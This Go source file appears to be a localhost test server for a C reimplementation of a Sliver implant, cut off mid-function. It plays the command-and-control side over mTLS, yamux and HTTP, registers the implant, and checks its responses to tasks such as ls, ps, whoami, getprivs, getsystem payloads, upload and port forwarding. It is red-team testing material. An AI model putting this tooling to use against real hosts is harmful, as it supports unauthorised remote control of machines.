// Command mtls-testserver is an end-to-end peer for the C implant's session
// loop: TLS 1.3 mTLS + MUX/1 + yamux + signed Envelope frames.
//
// It does what a Sliver server does at the protocol level, minus the RPC:
//
//  1. TLS 1.3, client certificate required (P-521)
//  2. reads the MUX/1 preface, starts a yamux server
//  3. accepts the register stream, verifies the frame signature and prints the
//     Register fields
//  4. opens its own stream, sends a signed Envelope{Type: MsgPing}
//  5. expects the implant to answer with Envelope{ID, UnknownMessageType:true}
//
// Fixtures (CA/server/client certs) and server.pub are written to -out.
package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/ecdsa"
	"crypto/ed25519"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/binary"
	"encoding/pem"
	"flag"
	"fmt"
	"io"
	"log"
	"math/big"
	"net"
	"net/http"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync/atomic"
	"time"

	"github.com/hashicorp/yamux"
	"golang.org/x/crypto/blake2b"
)

func signerFromAge(agePriv string) (ed25519.PrivateKey, ed25519.PublicKey) {
	seed := sha256.Sum256([]byte("env-signing-v1:" + agePriv))
	priv := ed25519.NewKeyFromSeed(seed[:])
	return priv, priv.Public().(ed25519.PublicKey)
}

func minisignText(pub ed25519.PublicKey) string {
	digest := blake2b.Sum256(pub)
	keyID := binary.LittleEndian.Uint64(digest[:8])
	raw := make([]byte, 42)
	raw[0], raw[1] = 0x45, 0x64
	binary.LittleEndian.PutUint64(raw[2:], keyID)
	copy(raw[10:], pub)
	return fmt.Sprintf("untrusted comment: minisign public key: %016X\n%s\n",
		keyID, base64.StdEncoding.EncodeToString(raw))
}

func rawSignature(priv ed25519.PrivateKey, pub ed25519.PublicKey, msg []byte) []byte {
	digest := blake2b.Sum256(pub)
	sig := make([]byte, 74)
	binary.LittleEndian.PutUint16(sig, 0x6445)
	binary.LittleEndian.PutUint64(sig[2:], binary.LittleEndian.Uint64(digest[:8]))
	copy(sig[10:], ed25519.Sign(priv, msg))
	return sig
}

func readFrame(r io.Reader) ([]byte, []byte, error) {
	sig := make([]byte, 74)
	if _, err := io.ReadFull(r, sig); err != nil {
		return nil, nil, err
	}
	var lenBuf [4]byte
	if _, err := io.ReadFull(r, lenBuf[:]); err != nil {
		return nil, nil, err
	}
	n := binary.LittleEndian.Uint32(lenBuf[:])
	if n == 0 || n > 8<<20 {
		return nil, nil, fmt.Errorf("bad frame length %d", n)
	}
	env := make([]byte, n)
	if _, err := io.ReadFull(r, env); err != nil {
		return nil, nil, err
	}
	return sig, env, nil
}

func writeFrame(w io.Writer, sig, env []byte) error {
	var lenBuf [4]byte
	binary.LittleEndian.PutUint32(lenBuf[:], uint32(len(env)))
	if _, err := w.Write(sig); err != nil {
		return err
	}
	if _, err := w.Write(lenBuf[:]); err != nil {
		return err
	}
	_, err := w.Write(env)
	return err
}

// envelopeFields walks a protobuf message and returns varint/length fields.
func envelopeFields(env []byte) (map[uint64]uint64, map[uint64][]byte) {
	varints := map[uint64]uint64{}
	bytesFields := map[uint64][]byte{}
	i := 0
	for i < len(env) {
		key, n := binary.Uvarint(env[i:])
		if n <= 0 {
			return varints, bytesFields
		}
		i += n
		field, wire := key>>3, key&7
		switch wire {
		case 0:
			v, n2 := binary.Uvarint(env[i:])
			if n2 <= 0 {
				return varints, bytesFields
			}
			i += n2
			varints[field] = v
		case 2:
			l, n2 := binary.Uvarint(env[i:])
			if n2 <= 0 {
				return varints, bytesFields
			}
			i += n2
			if int(l) < 0 || i+int(l) > len(env) {
				// A declared length past the end is a malformed frame, not a slice to grow: the
				// previous code sliced to capacity, which panicked on short messages.
				return varints, bytesFields
			}
			bytesFields[field] = env[i : i+int(l)]
			i += int(l)
		case 1:
			i += 8
		case 5:
			i += 4
		default:
			return varints, bytesFields
		}
	}
	return varints, bytesFields
}

type fixture struct {
	certPEM, keyPEM []byte
	cert            *x509.Certificate
	key             *ecdsa.PrivateKey
}

func caSubject(emptyName bool) pkix.Name {
	if emptyName {
		return pkix.Name{}
	}
	return pkix.Name{CommonName: "sliver-cpp test CA"}
}

func newCA(emptyName bool) (*x509.Certificate, *ecdsa.PrivateKey, *fixture, error) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, nil, nil, err
	}
	tmpl := &x509.Certificate{
		SerialNumber:          big.NewInt(1),
		Subject:               caSubject(emptyName),
		NotBefore:             time.Now().Add(-time.Hour),
		NotAfter:              time.Now().Add(24 * time.Hour),
		IsCA:                  true,
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageDigitalSignature,
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return nil, nil, nil, err
	}
	cert, _ := x509.ParseCertificate(der)
	return cert, key, &fixture{certPEM: pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der}), cert: cert, key: key}, nil
}

func issue(ca *x509.Certificate, caKey *ecdsa.PrivateKey, cn string, usage x509.ExtKeyUsage) (*fixture, error) {
	key, err := ecdsa.GenerateKey(elliptic.P521(), rand.Reader)
	if err != nil {
		return nil, err
	}
	tmpl := &x509.Certificate{
		SerialNumber: big.NewInt(time.Now().UnixNano()),
		Subject:      pkix.Name{CommonName: cn},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(24 * time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature,
		ExtKeyUsage:  []x509.ExtKeyUsage{usage},
		DNSNames:     []string{"localhost"},
		IPAddresses:  []net.IP{net.ParseIP("127.0.0.1")},
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, ca, &key.PublicKey, caKey)
	if err != nil {
		return nil, err
	}
	cert, _ := x509.ParseCertificate(der)
	keyDER, err := x509.MarshalECPrivateKey(key)
	if err != nil {
		return nil, err
	}
	return &fixture{
		certPEM: pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der}),
		keyPEM:  pem.EncodeToMemory(&pem.Block{Type: "EC PRIVATE KEY", Bytes: keyDER}),
		cert:    cert,
		key:     key,
	}, nil
}

// countField counts length-delimited occurrences of field `want` in a protobuf
// body (envelopeFields keeps only the last repeated value).
func countField(body []byte, want uint64) int {
	n := 0
	i := 0
	for i < len(body) {
		key, l := binary.Uvarint(body[i:])
		if l <= 0 {
			return n
		}
		i += l
		wire := key & 7
		field := key >> 3
		switch wire {
		case 0:
			_, l2 := binary.Uvarint(body[i:])
			if l2 <= 0 {
				return n
			}
			i += l2
		case 2:
			size, l2 := binary.Uvarint(body[i:])
			if l2 <= 0 {
				return n
			}
			i += l2 + int(size)
			if field == want {
				n++
			}
		default:
			return n
		}
	}
	return n
}

var beaconTaskInjected int32

// handleBeacon serves the beacon flow: one connection carries either a
// BeaconRegister(93) or a BeaconTasks(94). On the first empty check-in it hands
// the implant one `ls` task so the next check-in proves dispatch + result
// queueing.
func handleBeacon(conn net.Conn, clientPub ed25519.PublicKey, serverPriv ed25519.PrivateKey, serverPub ed25519.PublicKey) {
	defer conn.Close()

	if tc, ok := conn.(*tls.Conn); ok {
		if err := tc.Handshake(); err != nil {
			log.Printf("tls handshake: %v", err)
			return
		}
	}
	preface := make([]byte, 5)
	if _, err := io.ReadFull(conn, preface); err != nil || string(preface) != "MUX/1" {
		log.Printf("bad preface %q: %v", preface, err)
		return
	}
	ycfg := yamux.DefaultConfig()
	ycfg.LogOutput = io.Discard
	sess, err := yamux.Server(conn, ycfg)
	if err != nil {
		log.Printf("yamux: %v", err)
		return
	}
	defer sess.Close()

	// Aligned with the real server: one yamux session carries every check-in, and a
	// response envelope goes out on a NEW stream opened by the server (the server's
	// ImplantConnection sender loop does session.Open()); it is never written on the
	// stream that carried the request. The old fixture replied on the request stream and
	// closed the connection after one message, which misled the implant side.
	for {
		stream, err := sess.AcceptStream()
		if err != nil {
			log.Printf("beacon accept: %v", err)
			return
		}
		sig, env, err := readFrame(stream)
		if err != nil {
			log.Printf("beacon frame: %v", err)
			stream.Close()
			continue
		}
		if !ed25519.Verify(clientPub, env, sig[10:]) {
			log.Printf("beacon signature INVALID")
			stream.Close()
			continue
		}

		ev, eb := envelopeFields(env)
		body := eb[3]
		bv, bb := envelopeFields(body)

		switch ev[2] {
		case 93: // MsgBeaconRegister
			name := ""
			if reg, ok := bb[4]; ok {
				if _, rbb := envelopeFields(reg); rbb[1] != nil {
					name = string(rbb[1])
				}
			}
			fmt.Printf("BEACON REGISTER ok: id=%q interval=%d jitter=%d name=%q\n",
				string(bb[1]), int64(bv[2]), int64(bv[3]), name)
		case 94: // MsgBeaconTasks
			tasks := countField(body, 2)
			fmt.Printf("BEACON CHECKIN ok: tasks=%d\n", tasks)
			if tasks == 0 && atomic.CompareAndSwapInt32(&beaconTaskInjected, 0, 1) {
				id := string(bb[1])
				// Two tasks: an `ls` (must succeed) and a `portfwd` (must be refused by
				// the implant's capability gate rather than hanging).
				lsTask := makeEnvelope(7, 5, protoStr(1, "."))
				fwdTask := makeEnvelope(8, 80, protoStr(1, "127.0.0.1"))
				var bt []byte
				bt = append(bt, protoStr(1, id)...)
				for _, task := range [][]byte{lsTask, fwdTask} {
					bt = append(bt, appendUvarint(nil, 2<<3|2)...)
					bt = appendUvarint(bt, uint64(len(task)))
					bt = append(bt, task...)
				}
				bt = append(bt, appendUvarint(nil, 3<<3)...)
				bt = appendUvarint(bt, 1)
				reply := makeEnvelope(0, 94, bt)
				out, oerr := sess.Open()
				if oerr != nil {
					log.Printf("beacon reply stream: %v", oerr)
					stream.Close()
					return
				}
				_ = writeFrame(out, rawSignature(serverPriv, serverPub, reply), reply)
				time.Sleep(200 * time.Millisecond)
				out.Close()
				fmt.Printf("BEACON TASKS sent: ls(type=5,id=7) portfwd(type=80,id=8)\n")
			}
		default:
			fmt.Printf("BEACON unexpected type=%d\n", ev[2])
		}
		stream.Close()
	}
}

// runHTTP serves the same envelope protocol over plain HTTP: one framed envelope
// per request body, at most one framed reply in the response body. That is what
// channel_http.c implements, so this proves the POLL path end to end.
func runHTTP(addr, certDir string, useTLS bool, clientPub ed25519.PublicKey, serverPriv ed25519.PrivateKey, serverPub ed25519.PublicKey) {
	var injected int32

	handler := func(w http.ResponseWriter, r *http.Request) {
		fmt.Printf("HTTP REQ path=%q ua=%q\n", r.URL.RequestURI(), r.Header.Get("User-Agent"))
		body, err := io.ReadAll(io.LimitReader(r.Body, 3<<20))
		if err != nil {
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		if len(body) == 0 { // poll with nothing to send
			w.WriteHeader(http.StatusNoContent)
			return
		}
		sig, env, err := readFrame(bytes.NewReader(body))
		if err != nil {
			log.Printf("http frame: %v", err)
			w.WriteHeader(http.StatusBadRequest)
			return
		}
		if !ed25519.Verify(clientPub, env, sig[10:]) {
			log.Printf("http signature INVALID")
			w.WriteHeader(http.StatusForbidden)
			return
		}

		ev, eb := envelopeFields(env)
		switch ev[2] {
		case 1: // MsgRegister (session)
			rv, _ := envelopeFields(eb[3])
			fmt.Printf("HTTP REGISTER ok: name=%q os=%q arch=%q pid=%d c2=%q\n",
				string(rv[1]), string(rv[7]), string(rv[8]), int64(rv[6]), string(rv[4]))
		case 93: // MsgBeaconRegister
			bv, bb := envelopeFields(eb[3])
			fmt.Printf("HTTP BEACON REGISTER ok: id=%q interval=%d jitter=%d\n",
				string(bb[1]), int64(bv[2]), int64(bv[3]))
		case 94: // MsgBeaconTasks
			_, bb := envelopeFields(eb[3])
			tasks := countField(eb[3], 2)
			fmt.Printf("HTTP BEACON CHECKIN ok: tasks=%d\n", tasks)
			if tasks == 0 && atomic.CompareAndSwapInt32(&injected, 0, 1) {
				id := string(bb[1])
				task := makeEnvelope(7, 5, protoStr(1, "."))
				var bt []byte
				bt = append(bt, protoStr(1, id)...)
				bt = append(bt, appendUvarint(nil, 2<<3|2)...)
				bt = appendUvarint(bt, uint64(len(task)))
				bt = append(bt, task...)
				bt = append(bt, appendUvarint(nil, 3<<3)...)
				bt = appendUvarint(bt, 1)
				reply := makeEnvelope(0, 94, bt)
				var out bytes.Buffer
				if err := writeFrame(&out, rawSignature(serverPriv, serverPub, reply), reply); err != nil {
					log.Printf("http reply frame: %v", err)
					w.WriteHeader(http.StatusInternalServerError)
					return
				}
				w.Header().Set("Content-Type", "application/octet-stream")
				_, _ = w.Write(out.Bytes())
				fmt.Printf("HTTP TASK sent: type=5 id=7\n")
				return
			}
		default:
			fmt.Printf("HTTP unexpected type=%d\n", ev[2])
		}
		w.WriteHeader(http.StatusNoContent)
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/", handler)
	if useTLS {
		certFile := filepath.Join(certDir, "server.pem")
		keyFile := filepath.Join(certDir, "server.key")
		fmt.Printf("listening on %s (HTTPS C2, fixture certificate)\n", addr)
		if err := http.ListenAndServeTLS(addr, certFile, keyFile, mux); err != nil {
			log.Fatal(err)
		}
		return
	}
	fmt.Printf("listening on %s (plain HTTP C2)\n", addr)
	if err := http.ListenAndServe(addr, mux); err != nil {
		log.Fatal(err)
	}
}

// Soak knobs (v0.28 W4a). Package-level because the loop lives in handle(), which main only spawns.
var (
	soakMinutes  int
	soakInterval int
	// dropRounds: close the session after the checks for this many rounds, so the implant has to
	// reconnect. 0 = never drop.
	dropRounds int
)

func main() {
	addr := flag.String("addr", "127.0.0.1:9446", "listen address")
	agePriv := flag.String("age-priv", "", "age private key string the implant uses")
	outDir := flag.String("out", "build/mtls-fixtures", "fixture directory")
	emptyCA := flag.Bool("empty-ca", false, "generate the CA with an empty subject/issuer (Sliver style)")
	beaconMode := flag.Bool("beacon", false, "serve the beacon register/check-in flow instead of the session script")

	flag.IntVar(&soakMinutes, "soak-minutes", 0,
		"after the checks, keep the session alive this long, issuing ping+ls every interval")
	flag.IntVar(&soakInterval, "soak-interval", 30, "seconds between soak ticks")
	flag.IntVar(&dropRounds, "drop-rounds", 0,
		"close the session after the checks for this many rounds, forcing the implant to reconnect")
	httpMode := flag.Bool("http", false, "serve the C2 protocol over plain HTTP instead of mTLS+yamux")
	httpsMode := flag.Bool("https", false, "serve the C2 protocol over HTTPS (fixture certificate)")
	flag.Parse()

	if *agePriv == "" {
		log.Fatal("-age-priv is required")
	}
	fixturesDir = *outDir
	if err := os.MkdirAll(*outDir, 0o700); err != nil {
		log.Fatal(err)
	}
	_, clientPub := signerFromAge(*agePriv)

	serverSeed := sha256.Sum256([]byte("sliver-mtls-test-server"))
	serverPriv := ed25519.NewKeyFromSeed(serverSeed[:])
	serverPub := serverPriv.Public().(ed25519.PublicKey)

	caCert, caKey, ca, err := newCA(*emptyCA)
	if err != nil {
		log.Fatal(err)
	}
	server, err := issue(caCert, caKey, "sliver-cpp mtls server", x509.ExtKeyUsageServerAuth)
	if err != nil {
		log.Fatal(err)
	}
	client, err := issue(caCert, caKey, "sliver-cpp mtls client", x509.ExtKeyUsageClientAuth)
	if err != nil {
		log.Fatal(err)
	}
	for name, data := range map[string][]byte{
		"ca.pem": ca.certPEM, "server.pem": server.certPEM, "server.key": server.keyPEM,
		"client.pem": client.certPEM, "client.key": client.keyPEM,
		"server.pub": []byte(minisignText(serverPub)),
	} {
		if err := os.WriteFile(filepath.Join(*outDir, name), data, 0o600); err != nil {
			log.Fatal(err)
		}
	}

	if *httpMode || *httpsMode {
		runHTTP(*addr, *outDir, *httpsMode, clientPub, serverPriv, serverPub)
		return
	}

	pool := x509.NewCertPool()
	pool.AddCert(caCert)
	cfg := &tls.Config{
		MinVersion:   tls.VersionTLS13,
		MaxVersion:   tls.VersionTLS13,
		Certificates: []tls.Certificate{{Certificate: [][]byte{server.cert.Raw}, PrivateKey: server.key}},
		ClientAuth:   tls.RequireAndVerifyClientCert,
		ClientCAs:    pool,
	}
	ln, err := tls.Listen("tcp", *addr, cfg)
	if err != nil {
		log.Fatal(err)
	}
	fmt.Printf("listening on %s (TLS 1.3 mTLS + yamux)\n", *addr)
	fmt.Printf("fixtures in %s\n", *outDir)

	for {
		conn, err := ln.Accept()
		if err != nil {
			log.Printf("accept: %v", err)
			continue
		}
		go func() {
			if *beaconMode {
				handleBeacon(conn, clientPub, serverPriv, serverPub)
			} else {
				handle(conn, clientPub, serverPriv, serverPub)
			}
		}()
	}
}

func handle(conn net.Conn, clientPub ed25519.PublicKey, serverPriv ed25519.PrivateKey, serverPub ed25519.PublicKey) {
	n := atomic.AddInt32(&acceptCount, 1)
	fmt.Printf("ACCEPT %d\n", n)
	defer conn.Close()

	if tc, ok := conn.(*tls.Conn); ok {
		if err := tc.Handshake(); err != nil {
			log.Printf("tls handshake: %v", err)
			return
		}
		cs := tc.ConnectionState()
		log.Printf("tls: %s %s client-cert=%s", tls.VersionName(cs.Version),
			tls.CipherSuiteName(cs.CipherSuite), cs.PeerCertificates[0].Subject.CommonName)
	}

	preface := make([]byte, 5)
	if _, err := io.ReadFull(conn, preface); err != nil || string(preface) != "MUX/1" {
		log.Printf("bad preface %q: %v", preface, err)
		return
	}
	log.Printf("preface ok")

	ycfg := yamux.DefaultConfig()
	ycfg.LogOutput = io.Discard
	sess, err := yamux.Server(conn, ycfg)
	if err != nil {
		log.Printf("yamux: %v", err)
		return
	}
	defer sess.Close()

	stream, err := sess.AcceptStream()
	if err != nil {
		log.Printf("accept: %v", err)
		return
	}
	sig, env, err := readFrame(stream)
	if err != nil {
		log.Printf("register frame: %v", err)
		return
	}
	if !ed25519.Verify(clientPub, env, sig[10:]) {
		log.Printf("register signature INVALID")
		return
	}
	varints, bytesFields := envelopeFields(env)
	regType := varints[2]
	if regType != 1 {
		log.Printf("expected MsgRegister(1), got %d", regType)
		return
	}
	rv, rb := envelopeFields(bytesFields[3])
	if len(rb[5]) == 0 {
		fmt.Printf("REGISTER FAIL: Uid is empty (the console's getuid would print nothing)\n")
	} else if len(rb[6]) == 0 {
		fmt.Printf("REGISTER FAIL: Gid is empty (the console's getgid would print nothing)\n")
	} else {
		fmt.Printf("REGISTER uid=%q gid=%q\n", string(rb[5]), string(rb[6]))
	}
	fmt.Printf("REGISTER ok: name=%q hostname=%q os=%q arch=%q pid=%d config=%q c2=%q\n",
		string(rb[1]), string(rb[2]), string(rb[7]), string(rb[8]), int64(rv[9]),
		string(rb[16]), string(rb[11]))
	// The implant's own pid, used by the batch-3 assertions to prove who spawned a child.
	implantPid := int64(rv[9])

	// RPC: MsgLsReq(5) with LsReq{Path:"."} - the implant must answer with\r
	// MsgLs(6) carrying the directory listing.
	lsStream, err := sess.OpenStream()
	if err != nil {
		log.Printf("open ls stream: %v", err)
		return
	}
	lsReq := append([]byte{0x0a, 0x01, 0x2e}, 0x4a, 0x00) // Path "." + empty Request
	lsEnv := append([]byte{0x08, 0x2a, 0x10, 0x05, 0x1a, byte(len(lsReq))}, lsReq...)
	if err := writeFrame(lsStream, rawSignature(serverPriv, serverPub, lsEnv), lsEnv); err != nil {
		log.Printf("write ls req: %v", err)
		return
	}
	respStream, err := sess.AcceptStream()
	if err != nil {
		log.Printf("accept ls response stream: %v", err)
		return
	}
	lsSig, lsResp, err := readFrame(respStream)
	if err != nil {
		log.Printf("no ls response: %v", err)
		return
	}
	if !ed25519.Verify(clientPub, lsResp, lsSig[10:]) {
		log.Printf("ls response signature INVALID")
		return
	}
	lv, lb := envelopeFields(lsResp)
	if lv[2] != 6 {
		log.Printf("expected MsgLs(6), got %d", lv[2])
		return
	}
	path, files := parseLs(lb[3])
	fmt.Printf("LS ok: id=%d path=%q entries=%d first=%v\n", lv[1], path, len(files), firstN(files, 3))
	lsStream.Close()

	// RPC: MsgPwdReq(12) -> MsgPwd(13) with the working directory.
	pwdStream, err := sess.OpenStream()
	if err != nil {
		log.Printf("open pwd stream: %v", err)
		return
	}
	pwdEnv := []byte{0x08, 0x2b, 0x10, 0x0c, 0x1a, 0x02, 0x4a, 0x00}
	if err := writeFrame(pwdStream, rawSignature(serverPriv, serverPub, pwdEnv), pwdEnv); err != nil {
		log.Printf("write pwd req: %v", err)
		return
	}
	pwdRespStream, err := sess.AcceptStream()
	if err != nil {
		log.Printf("accept pwd response stream: %v", err)
		return
	}
	pwdSig, pwdResp, err := readFrame(pwdRespStream)
	if err != nil {
		log.Printf("no pwd response: %v", err)
		return
	}
	if !ed25519.Verify(clientPub, pwdResp, pwdSig[10:]) {
		log.Printf("pwd response signature INVALID")
		return
	}
	pv, pb := envelopeFields(pwdResp)
	_, pwdBody := envelopeFields(pb[3])
	fmt.Printf("PWD ok: type=%d id=%d cwd=%q\n", pv[2], pv[1], string(pwdBody[1]))
	pwdStream.Close()

	// Cd / Mkdir / Ps / Env / Rm through the generic helper.
	if _, cdBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 44, 11, protoStr(1, "."), 13); err != nil {
		log.Printf("cd failed: %v", err)
	} else {
		_, cb := envelopeFields(cdBody[3])
		fmt.Printf("CD ok: cwd=%q\n", string(cb[1]))
	}
	if _, mkBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 45, 16, protoStr(1, "build/rpc-tmp"), 17); err != nil {
		log.Printf("mkdir failed: %v", err)
	} else {
		_, mb := envelopeFields(mkBody[3])
		// os.MkdirAll: one call creates the whole missing chain.
		nested := "build/rpc-tmp/a/b/c"
		if _, nb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 47, 16, protoStr(1, nested), 17); err != nil {
			log.Printf("nested mkdir transport: %v", err)
		} else if _, nbInner := envelopeFields(nb[3]); len(nbInner[9]) != 0 {
			log.Printf("nested mkdir said %q, want success", string(nbInner[1]))
		} else if _, lb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 48, 5, protoStr(1, "build/rpc-tmp/a/b"), 6); err != nil {
			log.Printf("ls after nested mkdir: %v", err)
		} else {
			foundC := false
			for _, fi := range lsFileInfos(lb[3]) {
				if fi.name == "c" && fi.isDir {
					foundC = true
				}
			}
			if !foundC {
				log.Printf("nested mkdir did not create a/b/c")
			} else {
				fmt.Printf("MKDIR ok: path=%q, nested a/b/c created in one call\n", string(mb[1]))
			}
		}
	}
	if _, psBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 46, 18, nil, 19); err != nil {
		log.Printf("ps failed: %v", err)
	} else {
		_, pb2 := envelopeFields(psBody[3])
		count := 0
		for i := 0; i+1 < len(pb2[1]); {
			break
		}
		// count repeated field 3 (Processes) by scanning the message
		count = countRepeated(psBody[3])
		fmt.Printf("PS ok: processes=%d\n", count)
	}
	// v0.33 W1 batch 5: the last shared marker. "P2 MISC ok" stood for fifteen commands, so a red
	// run said "one of these is broken" and every refusal inside it was printed as a NOTE. Each
	// command now has its own marker and a fact that can fail.
	{
		failf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s FAIL: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		okf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s ok: %s\n", cmd, fmt.Sprintf(format, a...))
		}

		// ls ----------------------------------------------------------------
		// Name, size and mode per entry: a half-filled FileInfo is what a broken encoder returns,
		// and it still "answers".
		lsBase := "build/w5-misc"
		func() {
			const cmd = "LS"
			if _, _, err := rpcCall(sess, serverPriv, serverPub, clientPub, 850, 16, protoStr(1, lsBase), 17); err != nil {
				failf(cmd, "mkdir %s: %v", lsBase, err)
				return
			}
			up := append(protoStr(1, lsBase+"/m.txt"), protoStr(5, "m.txt")...)
			up = append(up, protoBytes(3, []byte("0123456789"))...)
			up = append(up, protoVarint(7, 1)...)
			if _, _, err := rpcCall(sess, serverPriv, serverPub, clientPub, 851, 9, up, 10); err != nil {
				failf(cmd, "staging m.txt: %v", err)
				return
			}
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 852, 5, protoStr(1, lsBase), 6)
			if err != nil {
				failf(cmd, "ls: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "ls refused: %s", e)
				return
			}
			named, sized, moded := fileInfoStats(b[3])
			if named == 0 {
				failf(cmd, "no named entries")
				return
			}
			if sized == 0 || moded == 0 {
				failf(cmd, "%d entries, %d with a size, %d with a mode", named, sized, moded)
				return
			}
			// The console rebuilds a FixedZone from Ls.Timezone/TimezoneOffset before printing
			// every mtime; both empty (the old answer) meant every listing was shown in UTC.
			zone := firstString(b[3], 4)
			zoneOffset, hasOffset, offsetErr := protoInt64Field(b[3], 5)
			if offsetErr != nil || !hasOffset {
				failf(cmd, "no TimezoneOffset in the response (zone %q)", zone)
				return
			}
			_, wantOffset := time.Now().Zone()
			if int(zoneOffset) != wantOffset {
				failf(cmd, "TimezoneOffset=%d, but this host is %d seconds east of UTC", zoneOffset, wantOffset)
				return
			}
			if zone == "" {
				failf(cmd, "empty Timezone name")
				return
			}
			entries := lsFileInfos(b[3])
			if len(entries) == 0 || entries[0].name != "." || !entries[0].isDir {
				failf(cmd, "the listing does not start with the %q directory entry (%d entries)", ".", len(entries))
				return
			}
			owners := 0
			for _, fi := range entries {
				if fi.uid != "" {
					owners++
				}
			}
			if runtime.GOOS == "windows" {
				// Windows has no numeric owner; the Go implant leaves Uid/Gid empty there too.
				if owners != 0 {
					failf(cmd, "%d Windows entries carry a uid, want none", owners)
					return
				}
			} else if owners == 0 {
				failf(cmd, "no entry carries a uid (the client's owner column stays empty)")
				return
			}
			// A UTF-8 name has to survive the protocol: Windows used the ANSI APIs, so a directory
			// with one Chinese file name made the server reject the whole reply.
			// Created from the host side (the peer runs on the same machine): what ls has to prove
			// is that an existing non-ASCII name comes back as valid UTF-8, not that upload can
			// create one - that is upload's own acceptance item.
			const unicodeName = "\u4e2d\u6587-w33.txt"
			if err := os.WriteFile(filepath.Join(lsBase, unicodeName), []byte("x"), 0o644); err != nil {
				failf(cmd, "staging %s on the host: %v", unicodeName, err)
				return
			}
			_, ub, err := rpcCall(sess, serverPriv, serverPub, clientPub, 861, 5, protoStr(1, lsBase), 6)
			if err != nil {
				failf(cmd, "ls after staging a UTF-8 name: %v", err)
				return
			}
			found := false
			for _, fi := range lsFileInfos(ub[3]) {
				if fi.name == unicodeName {
					found = true
				}
			}
			if !found {
				failf(cmd, "the listing does not contain %q", unicodeName)
				return
			}
			// Glob: `ls <dir>/<pattern>` filters, and a filtered listing has no "." row.
			_, gb3, err := rpcCall(sess, serverPriv, serverPub, clientPub, 862, 5, protoStr(1, lsBase+"/*.txt"), 6)
			if err != nil {
				failf(cmd, "ls with a pattern: %v", err)
				return
			}
			globbed := lsFileInfos(gb3[3])
			for _, fi := range globbed {
				if !strings.HasSuffix(fi.name, ".txt") {
					failf(cmd, "pattern *.txt returned %q", fi.name)
					return
				}
				if fi.name == "." {
					failf(cmd, "a filtered listing still carries the %q row", ".")
					return
				}
			}
			if len(globbed) < 2 {
				failf(cmd, "pattern *.txt matched %d entries, want at least 2", len(globbed))
				return
			}
			// A directory that does not exist is an error, not an empty table.
			_, mb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 863, 5,
				protoStr(1, "build/w33-no-such-dir/x.txt"), 6)
			if err != nil {
				failf(cmd, "ls of a missing directory: %v", err)
				return
			}
			if e := responseErr(mb[3]); e == "" {
				failf(cmd, "ls of a missing directory returned %d entries and no error", len(lsFileInfos(mb[3])))
				return
			} else if strings.Contains(e, "successfully") || strings.Contains(e, "\u6210\u529f\u5b8c\u6210") {
				// A stale Win32 error code renders as "The operation completed successfully."
				failf(cmd, "the missing-directory error says %q, which is the success text", e)
				return
			}
			if detail := downloadEdges(sess, serverPriv, serverPub, clientPub); detail != "" {
				failf("DOWNLOAD", "%s", detail)
				return
			}
			okf(cmd, "%d entries, %d with a size, %d with a mode; zone %q %+ds east of UTC; %d owners; UTF-8 name kept; %d matched *.txt; missing dir refused",
				named, sized, moded, zone, zoneOffset, owners, len(globbed))
		}()

		if detail := getsystemBigPayload(sess, serverPriv, serverPub, clientPub); detail != "" {
			failf("GETSYSTEM", "%s", detail)
		} else {
			okf("GETSYSTEM", "a 9 MiB payload is received and answered")
		}
		if detail := uploadEdges(sess, serverPriv, serverPub, clientPub); detail != "" {
			failf("UPLOAD", "%s", detail)
		} else {
			okf("UPLOAD", "UTF-8 member name kept, FileName honoured, a tar.gz directory unpacked (2 files)")
		}

		// whoami ------------------------------------------------------------
		identity := ""
		func() {
			const cmd = "WHOAMI"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 854, 100, nil, 101)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			identity = firstString(b[3], 1)
			if identity == "" {
				failf(cmd, "empty identity")
				return
			}
			if !strings.Contains(identity, "\\") {
				failf(cmd, "identity %q is not DOMAIN\\user", identity)
				return
			}
			okf(cmd, "%q", identity)
		}()

		// getprivs ----------------------------------------------------------
		func() {
			const cmd = "GETPRIVS"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 855, 87, nil, 87)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			entries := protoCollect(b[3], 1)
			if len(entries) == 0 {
				failf(cmd, "no privileges returned")
				return
			}
			named := 0
			for _, e := range entries {
				if firstString(e, 1) != "" {
					named++
				}
			}
			if named == 0 {
				failf(cmd, "%d privileges, none with a name", len(entries))
				return
			}
			integrity := firstString(b[3], 2)
			if integrity == "" {
				failf(cmd, "ProcessIntegrity is empty")
				return
			}
			okf(cmd, "%d privileges (%d named), integrity %q", len(entries), named, integrity)
		}()

		// rev2self ----------------------------------------------------------
		func() {
			const cmd = "REV2SELF"
